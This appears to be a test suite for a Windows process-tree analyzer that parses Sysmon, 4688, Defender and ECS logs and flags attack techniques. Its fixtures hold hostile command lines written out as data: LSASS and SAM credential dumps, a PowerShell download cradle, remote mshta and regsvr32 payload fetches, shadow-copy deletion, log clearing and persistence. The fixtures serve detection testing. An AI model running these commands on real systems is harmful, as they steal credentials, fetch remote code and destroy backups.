import assert from "node:assert/strict";
import { test } from "node:test";

import { analyze, branchIds, decodeEncodedCommand, editDistance, normPath, parseEvents, parsePid, parseTime, toCsv, treeText } from "../assets/js/lib/proctree.js";

const SYS32 = "C:\\Windows\\System32";

function sysmon({ guid, pguid, pid, ppid, image, cmd = "", pimage = "", time = "2026-12-20 10:00:00.000", user = "LAB\\ana.ruiz" }) {
  const d = (k, v) => `<Data Name="${k}">${String(v).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/"/g, "&quot;")}</Data>`;
  return `<Event><System><EventID>1</EventID><Computer>ws1.lab.example</Computer></System><EventData>${d("UtcTime", time)}${d("ProcessGuid", `{${guid}}`)}${d("ProcessId", pid)}${d("Image", image)}${d("CommandLine", cmd)}${d("User", user)}${d("ParentProcessGuid", `{${pguid}}`)}${d("ParentProcessId", ppid)}${d("ParentImage", pimage)}</EventData></Event>`;
}
const G = (n) => `00000000-0000-0000-0000-${String(n).padStart(12, "0")}`;
const rec = (o) => JSON.stringify({ ActionType: "ProcessCreated", DeviceName: "ws2", ...o });
const flagIds = (r, name) => r.nodes.filter((n) => n.name.toLowerCase() === name).flatMap((n) => n.flags.map((f) => f.id));

test("proctree: helpers parse PIDs, times, paths and distances", () => {
  assert.equal(parsePid("0x1a2c"), 6700);
  assert.equal(parsePid("4120"), 4120);
  assert.equal(parsePid(812), 812);
  assert.equal(parsePid("n/a"), null);
  assert.equal(parseTime("2026-12-20 10:00:00.123"), Date.UTC(2026, 11, 20, 10, 0, 0, 123));
  assert.equal(parseTime("2026-12-20T10:00:00.1234567Z"), Date.UTC(2026, 11, 20, 10, 0, 0, 123));
  assert.ok(Number.isNaN(parseTime("")));
  assert.equal(normPath("\\Device\\HarddiskVolume3\\Windows\\System32\\svchost.exe"), "\\windows\\system32\\svchost.exe");
  assert.equal(normPath("%SystemRoot%\\System32\\lsass.exe"), "\\windows\\system32\\lsass.exe");
  assert.equal(editDistance("scvhost.exe", "svchost.exe"), 1, "a swap counts as one edit");
  assert.equal(editDistance("svch0st.exe", "svchost.exe"), 1);
});

test("proctree: Sysmon XML links by ProcessGuid and builds a ghost root for a missing parent", () => {
  const xml = [
    sysmon({ guid: G(2), pguid: G(1), pid: 200, ppid: 100, image: "C:\\Windows\\explorer.exe", pimage: `${SYS32}\\userinit.exe` }),
    sysmon({ guid: G(3), pguid: G(2), pid: 300, ppid: 200, image: `${SYS32}\\cmd.exe`, cmd: "cmd.exe", pimage: "C:\\Windows\\explorer.exe", time: "2026-12-20 10:00:05.000" }),
    sysmon({ guid: G(4), pguid: G(3), pid: 400, ppid: 300, image: `${SYS32}\\notepad.exe`, cmd: "notepad a&b.txt", pimage: `${SYS32}\\cmd.exe`, time: "2026-12-20 10:00:06.000" }),
  ].join("\n");
  const r = analyze(xml);
  assert.deepEqual(r.formats, { "sysmon-xml": 3 });
  assert.equal(r.roots.length, 1);
  const ghost = r.roots[0];
  assert.equal(ghost.ghost, true);
  assert.equal(ghost.name, "userinit.exe");
  assert.equal(ghost.children[0].name, "explorer.exe");
  assert.equal(ghost.children[0].children[0].children[0].cmd, "notepad a&b.txt", "XML entities are decoded");
  assert.equal(r.findings.length, 0, "an ordinary chain raises nothing");
});

test("proctree: Security 4688 XML uses hex PIDs and copes with PID reuse", () => {
  const ev = (pid, ppid, image, cmd, time, parent) =>
    `<Event><System><EventID>4688</EventID><TimeCreated SystemTime="${time}"/><Computer>web1</Computer></System><EventData><Data Name="SubjectUserName">svc-web</Data><Data Name="SubjectDomainName">LAB</Data><Data Name="NewProcessId">${pid}</Data><Data Name="NewProcessName">${image}</Data><Data Name="ProcessId">${ppid}</Data><Data Name="CommandLine">${cmd}</Data><Data Name="TargetUserName">-</Data><Data Name="ParentProcessName">${parent}</Data></EventData></Event>`;
  const xml = [
    ev("0x100", "0x10", `${SYS32}\\cmd.exe`, "cmd /c first", "2026-12-20T10:00:00.0000000Z", `${SYS32}\\explorer.exe`),
    ev("0x200", "0x100", `${SYS32}\\whoami.exe`, "whoami", "2026-12-20T10:00:01.0000000Z", `${SYS32}\\cmd.exe`),
    ev("0x100", "0x10", `${SYS32}\\cmd.exe`, "cmd /c second", "2026-12-20T11:00:00.0000000Z", `${SYS32}\\explorer.exe`),
    ev("0x300", "0x100", `${SYS32}\\hostname.exe`, "hostname", "2026-12-20T11:00:01.0000000Z", `${SYS32}\\cmd.exe`),
  ].join("");
  const r = analyze(xml);
  assert.equal(r.events.length, 4);
  const whoami = r.nodes.find((n) => n.name === "whoami.exe");
  const host = r.nodes.find((n) => n.name === "hostname.exe");
  assert.equal(whoami.pid, 0x200);
  assert.equal(whoami.user, "LAB\\svc-web");
  assert.equal(whoami.parent.cmd, "cmd /c first");
  assert.equal(host.parent.cmd, "cmd /c second", "the reused PID links to the most recent earlier process");
});

test("proctree: Event Viewer text blocks for Sysmon and 4688", () => {
  const text = [
    "Process Create:",
    "RuleName: -",
    "UtcTime: 2026-12-20 10:00:00.000",
    "ProcessGuid: {11111111-0000-0000-0000-000000000001}",
    "ProcessId: 500",
    "Image: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    "CommandLine: \"EXCEL.EXE\" C:\\Users\\x\\book.xlsm",
    "User: LAB\\x",
    "ParentProcessId: 400",
    "ParentImage: C:\\Windows\\explorer.exe",
    "Process Create:",
    "UtcTime: 2026-12-20 10:00:03.000",
    "ProcessGuid: {11111111-0000-0000-0000-000000000002}",
    "ProcessId: 600",
    "Image: C:\\Windows\\System32\\mshta.exe",
    "CommandLine: mshta.exe http://198.51.100.5/a.hta",
    "ParentProcessGuid: {11111111-0000-0000-0000-000000000001}",
    "ParentProcessId: 500",
    "ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    "",
    "A new process has been created.",
    "Creator Subject:",
    "\tAccount Name:\t\tWS1$",
    "\tAccount Domain:\t\tLAB",
    "",
    "Target Subject:",
    "\tAccount Name:\t\tbob",
    "\tAccount Domain:\t\tLAB",
    "",
    "Process Information:",
    "\tNew Process ID:\t\t0x2a0",
    "\tNew Process Name:\tC:\\Windows\\System32\\cmd.exe",
    "\tCreator Process ID:\t0x258",
    "\tCreator Process Name:\tC:\\Windows\\System32\\mshta.exe",
    "\tProcess Command Line:\tcmd.exe /c echo hi",
  ].join("\n");
  const r = parseEvents(text);
  assert.deepEqual(r.formats, { "sysmon-text": 2, "4688-text": 1 });
  const cmd = r.events.find((e) => e.source === "4688-text");
  assert.equal(cmd.pid, 0x2a0);
  assert.equal(cmd.ppid, 0x258);
  assert.equal(cmd.user, "LAB\\bob", "the target subject is the new process's account");
  const a = analyze(text);
  assert.ok(flagIds(a, "mshta.exe").includes("office-child"));
  assert.ok(flagIds(a, "mshta.exe").includes("mshta-remote"));
  assert.ok(flagIds(a, "cmd.exe").includes("script-host-shell"));
  assert.equal(a.nodes.find((n) => n.name === "cmd.exe").parent.name, "mshta.exe", "4688 PID 0x258 = 600 links to mshta");
});

test("proctree: Defender JSON array, NDJSON and ECS records", () => {
  const defender = JSON.stringify([
    { Timestamp: "2026-12-20T10:00:00Z", DeviceName: "ws2", ActionType: "ProcessCreated", FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessId: 70, ProcessCommandLine: "cmd /c whoami", AccountDomain: "lab", AccountName: "eve", InitiatingProcessId: 60, InitiatingProcessFileName: "w3wp.exe", InitiatingProcessFolderPath: `${SYS32}\\inetsrv\\w3wp.exe` },
    { Timestamp: "2026-12-20T10:00:01Z", DeviceName: "ws2", ActionType: "ProcessCreated", FileName: "whoami.exe", FolderPath: `${SYS32}\\whoami.exe`, ProcessId: 71, ProcessCommandLine: "whoami", InitiatingProcessId: 70, InitiatingProcessFileName: "cmd.exe" },
    { Timestamp: "2026-12-20T10:00:02Z", DeviceName: "ws2", ActionType: "ConnectionSuccess", ProcessId: 72, FileName: "x.exe" },
  ]);
  const r = analyze(defender);
  assert.equal(r.events.length, 2);
  assert.equal(r.skipped, 1, "non process-creation records are skipped");
  assert.equal(r.nodes[0].user, "lab\\eve");
  assert.equal(r.nodes[1].parent, r.nodes[0]);
  assert.ok(r.findings.some((f) => f.id === "webshell" && f.attack === "T1505.003"));

  const ecs = [
    JSON.stringify({ "@timestamp": "2026-12-20T10:00:00Z", event: { category: ["process"], type: ["start"] }, host: { name: "h1" }, process: { pid: 10, entity_id: "e10", executable: `${SYS32}\\services.exe`, command_line: "services.exe", parent: { pid: 5, executable: `${SYS32}\\wininit.exe` } } }),
    JSON.stringify({ "@timestamp": "2026-12-20T10:00:01Z", event: { category: ["process"], type: ["start"] }, host: { name: "h1" }, process: { pid: 11, entity_id: "e11", executable: `${SYS32}\\cmd.exe`, command_line: "cmd.exe /c echo x > \\\\127.0.0.1\\ADMIN$\\out.txt", parent: { pid: 10, entity_id: "e10", executable: `${SYS32}\\services.exe` } } }),
    JSON.stringify({ "@timestamp": "2026-12-20T10:00:02Z", event: { category: ["process"], type: ["end"] }, host: { name: "h1" }, process: { pid: 11, executable: `${SYS32}\\cmd.exe` } }),
  ].join("\n");
  const e = analyze(ecs);
  assert.equal(e.events.length, 2);
  assert.equal(e.nodes[1].parent, e.nodes[0], "linked by entity_id");
  assert.ok(flagIds(e, "cmd.exe").includes("service-shell"));
});

test("proctree: CSV with a header row", () => {
  const csv = [
    "TimeGenerated [UTC],Computer,EventID,NewProcessId,NewProcessName,ProcessId,ParentProcessName,CommandLine,SubjectUserName,SubjectDomainName",
    `2026-12-20T10:00:00Z,srv1,4688,0x50,${SYS32}\\vssadmin.exe,0x40,${SYS32}\\cmd.exe,"vssadmin delete shadows /all /quiet",admin,LAB`,
    `2026-12-20T10:00:01Z,srv1,4688,0x51,${SYS32}\\bcdedit.exe,0x40,${SYS32}\\cmd.exe,"bcdedit /set {default} recoveryenabled No",admin,LAB`,
  ].join("\n");
  const r = analyze(csv);
  assert.equal(r.events.length, 2);
  assert.equal(r.nodes[0].pid, 0x50);
  assert.equal(r.nodes[0].ppid, 0x40);
  assert.equal(r.roots.length, 1, "siblings share one ghost parent");
  const f = r.findings.find((x) => x.id === "inhibit-recovery");
  assert.equal(f.attack, "T1490");
  assert.equal(f.nodeIds.length, 2);
});

test("proctree: PowerShell encoded, hidden and download cradle", () => {
  const b64 = Buffer.from("Write-Output 'sockit sample'", "utf16le").toString("base64");
  assert.equal(decodeEncodedCommand(`powershell.exe -NoP -E ${b64}`), "Write-Output 'sockit sample'");
  assert.equal(decodeEncodedCommand("powershell.exe -ExecutionPolicy Bypass -File a.ps1"), "");
  const r = analyze(
    [
      rec({ ProcessId: 1, FileName: "powershell.exe", FolderPath: `${SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe`, ProcessCommandLine: `powershell -WindowStyle Hidden -enc ${b64}`, InitiatingProcessId: 9, InitiatingProcessFileName: "wscript.exe" }),
      rec({ ProcessId: 2, FileName: "powershell.exe", FolderPath: `${SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe`, ProcessCommandLine: "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.9/a')\"" }),
      rec({ ProcessId: 3, FileName: "powershell.exe", FolderPath: `${SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe`, ProcessCommandLine: "powershell -ExecutionPolicy RemoteSigned -File C:\\Scripts\\backup.ps1" }),
    ].join("\n"),
  );
  const [a, b, c] = r.nodes;
  assert.deepEqual(a.flags.map((f) => f.id).sort(), ["ps-encoded", "ps-hidden", "script-host-shell"]);
  assert.equal(a.decoded, "Write-Output 'sockit sample'");
  assert.ok(b.flags.some((f) => f.id === "ps-cradle"));
  assert.equal(c.flags.length, 0, "an ordinary signed-script run is not flagged");
});

test("proctree: credential theft, LOLBins and persistence", () => {
  const p = (pid, file, cmd, parent = "cmd.exe") => rec({ ProcessId: pid, FileName: file, FolderPath: `${SYS32}\\${file}`, ProcessCommandLine: cmd, InitiatingProcessId: 999, InitiatingProcessFileName: parent });
  const r = analyze(
    [
      p(1, "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\x.dmp full"),
      p(2, "procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe out.dmp"),
      p(3, "reg.exe", "reg save HKLM\\SAM C:\\Temp\\sam.save"),
      p(4, "regsvr32.exe", "regsvr32 /s /n /u /i:http://198.51.100.3/file.sct scrobj.dll"),
      p(5, "certutil.exe", "certutil -decode payload.txt payload.exe"),
      p(6, "schtasks.exe", "schtasks /create /tn Updater /tr C:\\Users\\Public\\u.exe /sc minute"),
      p(7, "reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d C:\\Users\\Public\\u.exe"),
      p(8, "wevtutil.exe", "wevtutil cl Security"),
      p(9, "net.exe", "net user helpdesk P@ssw0rd1 /add"),
    ].join("\n"),
  );
  const ids = (pid) => r.nodes.find((n) => n.pid === pid).flags.map((f) => `${f.id}:${f.attack}`);
  assert.ok(ids(1).includes("lsass-dump:T1003.001"));
  assert.ok(ids(2).includes("lsass-dump:T1003.001"));
  assert.ok(ids(3).includes("hive-dump:T1003.002"));
  assert.ok(ids(4).includes("regsvr32-abuse:T1218.010"));
  assert.ok(ids(5).includes("certutil:T1140"));
  assert.ok(ids(6).includes("schtask-create:T1053.005"));
  assert.ok(ids(7).includes("run-key:T1547.001"));
  assert.ok(ids(8).includes("log-clear:T1070.001"));
  assert.ok(ids(9).includes("user-add:T1136.001"));
});

test("proctree: a shell wrapper does not double-count its child's command", () => {
  const r = analyze(
    [
      rec({ Timestamp: "2026-12-20T10:00:00Z", ProcessId: 20, FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessCommandLine: "cmd /c vssadmin delete shadows /all /quiet", InitiatingProcessId: 5, InitiatingProcessFileName: "explorer.exe" }),
      rec({ Timestamp: "2026-12-20T10:00:01Z", ProcessId: 21, FileName: "vssadmin.exe", FolderPath: `${SYS32}\\vssadmin.exe`, ProcessCommandLine: "vssadmin delete shadows /all /quiet", InitiatingProcessId: 20, InitiatingProcessFileName: "cmd.exe" }),
    ].join("\n"),
  );
  assert.deepEqual(flagIds(r, "cmd.exe"), []);
  assert.deepEqual(flagIds(r, "vssadmin.exe"), ["inhibit-recovery"]);
});

test("proctree: masquerading by folder, parent and look-alike name", () => {
  const r = analyze(
    [
      rec({ ProcessId: 1, FileName: "svchost.exe", FolderPath: "C:\\ProgramData\\svchost.exe", ProcessCommandLine: "svchost.exe -k x", InitiatingProcessId: 9, InitiatingProcessFileName: "services.exe" }),
      rec({ ProcessId: 2, FileName: "svchost.exe", FolderPath: `${SYS32}\\svchost.exe`, ProcessCommandLine: "svchost.exe -k netsvcs", InitiatingProcessId: 9, InitiatingProcessFileName: "services.exe" }),
      rec({ ProcessId: 3, FileName: "lsass.exe", FolderPath: `${SYS32}\\lsass.exe`, ProcessCommandLine: "lsass.exe", InitiatingProcessId: 8, InitiatingProcessFileName: "explorer.exe" }),
      rec({ ProcessId: 4, FileName: "scvhost.exe", FolderPath: "C:\\Users\\kim\\AppData\\Local\\Temp\\scvhost.exe", ProcessCommandLine: "scvhost.exe" }),
      rec({ ProcessId: 5, FileName: "svchost.exe", FolderPath: "C:\\Windows\\SysWOW64\\svchost.exe", ProcessCommandLine: "svchost.exe -k wow", InitiatingProcessId: 9, InitiatingProcessFileName: "services.exe" }),
    ].join("\n"),
  );
  const ids = (pid) => r.nodes.find((n) => n.pid === pid).flags.map((f) => f.id);
  assert.ok(ids(1).includes("masquerade-path"));
  assert.deepEqual(ids(2), [], "the real svchost under services.exe is clean");
  assert.ok(ids(3).includes("masquerade-parent"));
  assert.ok(ids(4).includes("masquerade-name"));
  assert.ok(ids(4).includes("user-path"));
  assert.deepEqual(ids(5), []);
});

test("proctree: recon burst groups commands under one session, not a lone whoami", () => {
  const at = (s) => `2026-12-20T10:${String(Math.floor(s / 60)).padStart(2, "0")}:${String(s % 60).padStart(2, "0")}Z`;
  const kid = (pid, file, cmd, s) => rec({ Timestamp: at(s), ProcessId: pid, FileName: file, FolderPath: `${SYS32}\\${file}`, ProcessCommandLine: cmd, InitiatingProcessId: 100, InitiatingProcessFileName: "cmd.exe" });
  const shell = rec({ Timestamp: at(0), ProcessId: 100, FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessCommandLine: "cmd.exe", InitiatingProcessId: 50, InitiatingProcessFileName: "explorer.exe" });
  const burst = analyze([shell, kid(1, "whoami.exe", "whoami /all", 10), kid(2, "net.exe", "net user /domain", 30), kid(3, "ipconfig.exe", "ipconfig /all", 50), kid(4, "systeminfo.exe", "systeminfo", 70)].join("\n"));
  const f = burst.findings.find((x) => x.id === "recon-burst");
  assert.ok(f, "four discovery tools in a minute is a burst");
  assert.equal(f.severity, "medium");
  for (const id of ["T1033", "T1087", "T1016", "T1082"]) assert.ok(f.attack.includes(id), id);
  const spread = analyze([shell, kid(1, "whoami.exe", "whoami", 10), kid(2, "ipconfig.exe", "ipconfig", 1500), kid(3, "systeminfo.exe", "systeminfo", 3000)].join("\n"));
  assert.ok(!spread.findings.some((x) => x.id === "recon-burst"), "spread over 50 minutes is not a burst");
  const lone = analyze([shell, kid(1, "whoami.exe", "whoami", 10)].join("\n"));
  assert.equal(lone.findings.length, 0);
});

test("proctree: lateral movement parents (WMI, services, WinRM, PsExec)", () => {
  const r = analyze(
    [
      rec({ ProcessId: 1, FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessCommandLine: "cmd.exe /Q /c cd \\ 1> \\\\127.0.0.1\\ADMIN$\\__1 2>&1", InitiatingProcessId: 9, InitiatingProcessFileName: "WmiPrvSE.exe" }),
      rec({ ProcessId: 2, FileName: "powershell.exe", FolderPath: `${SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe`, ProcessCommandLine: "powershell", InitiatingProcessId: 8, InitiatingProcessFileName: "wsmprovhost.exe" }),
      rec({ ProcessId: 3, FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessCommandLine: "cmd.exe", InitiatingProcessId: 7, InitiatingProcessFileName: "PSEXESVC.exe" }),
      rec({ ProcessId: 4, FileName: "PsExec64.exe", FolderPath: "C:\\Tools\\PsExec64.exe", ProcessCommandLine: "PsExec64.exe \\\\10.0.0.5 -s cmd.exe" }),
    ].join("\n"),
  );
  const ids = (pid) => r.nodes.find((n) => n.pid === pid).flags.map((f) => `${f.id}:${f.attack}`);
  assert.ok(ids(1).includes("wmi-shell:T1047"));
  assert.ok(ids(2).includes("winrm-child:T1021.006"));
  assert.ok(ids(3).includes("psexesvc:T1569.002, T1021.002"));
  assert.ok(ids(4).includes("remote-exec-cmd:T1569.002, T1021.002"));
});

test("proctree: tree text, CSV and flagged-branch filter", () => {
  const r = analyze(
    [
      rec({ Timestamp: "2026-12-20T10:00:00Z", ProcessId: 1, FileName: "WINWORD.EXE", FolderPath: "C:\\Office\\WINWORD.EXE", ProcessCommandLine: "WINWORD.EXE doc.docm", InitiatingProcessId: 0, InitiatingProcessFileName: "explorer.exe" }),
      rec({ Timestamp: "2026-12-20T10:00:01Z", ProcessId: 2, FileName: "cmd.exe", FolderPath: `${SYS32}\\cmd.exe`, ProcessCommandLine: 'cmd /c "echo, quoted"', InitiatingProcessId: 1, InitiatingProcessFileName: "WINWORD.EXE" }),
      rec({ Timestamp: "2026-12-20T10:00:02Z", ProcessId: 3, FileName: "notepad.exe", FolderPath: `${SYS32}\\notepad.exe`, ProcessCommandLine: "notepad.exe", InitiatingProcessId: 77, InitiatingProcessFileName: "explorer.exe" }),
    ].join("\n"),
  );
  const text = treeText(r);
  assert.match(text, /explorer\.exe \[0\]\s+\(parent not in data\)/);
  assert.match(text, /└── WINWORD\.EXE \[1\]/);
  assert.match(text, /cmd\.exe \[2\].*!! Office app started a shell or LOLBin \(T1204\.002\)/);
  const keep = branchIds(r, (n) => n.flags.length > 0);
  const filtered = treeText(r, { keep });
  assert.ok(filtered.includes("cmd.exe [2]"));
  assert.ok(!filtered.includes("notepad"), "unflagged branches are hidden");
  const csv = toCsv(r).split("\n");
  assert.equal(csv.length, 1 + 5, "header + 3 processes + 2 ghost parents");
  assert.ok(csv.some((l) => l.includes('"cmd /c ""echo, quoted"""')), "quotes are escaped");
});

test("proctree: junk, empty and huge inputs", () => {
  assert.equal(analyze("").events.length, 0);
  assert.equal(analyze("hello world\nnothing here").events.length, 0);
  const lines = [];
  for (let i = 0; i < 20000; i++) lines.push(rec({ Timestamp: `2026-12-20T10:00:00.${String(i % 1000).padStart(3, "0")}Z`, ProcessId: 1000 + i, FileName: "conhost.exe", FolderPath: `${SYS32}\\conhost.exe`, ProcessCommandLine: "conhost.exe 0xffffffff", InitiatingProcessId: i < 500 ? 1000 + i - 1 : 1000 + (i % 50), InitiatingProcessFileName: "conhost.exe" }));
  const t0 = Date.now();
  const r = analyze(lines.join("\n"));
  assert.equal(r.events.length, 20000);
  assert.ok(treeText(r).length > 0, "a 500-deep chain with thousands of children renders without recursion");
  assert.ok(Date.now() - t0 < 15000);
});
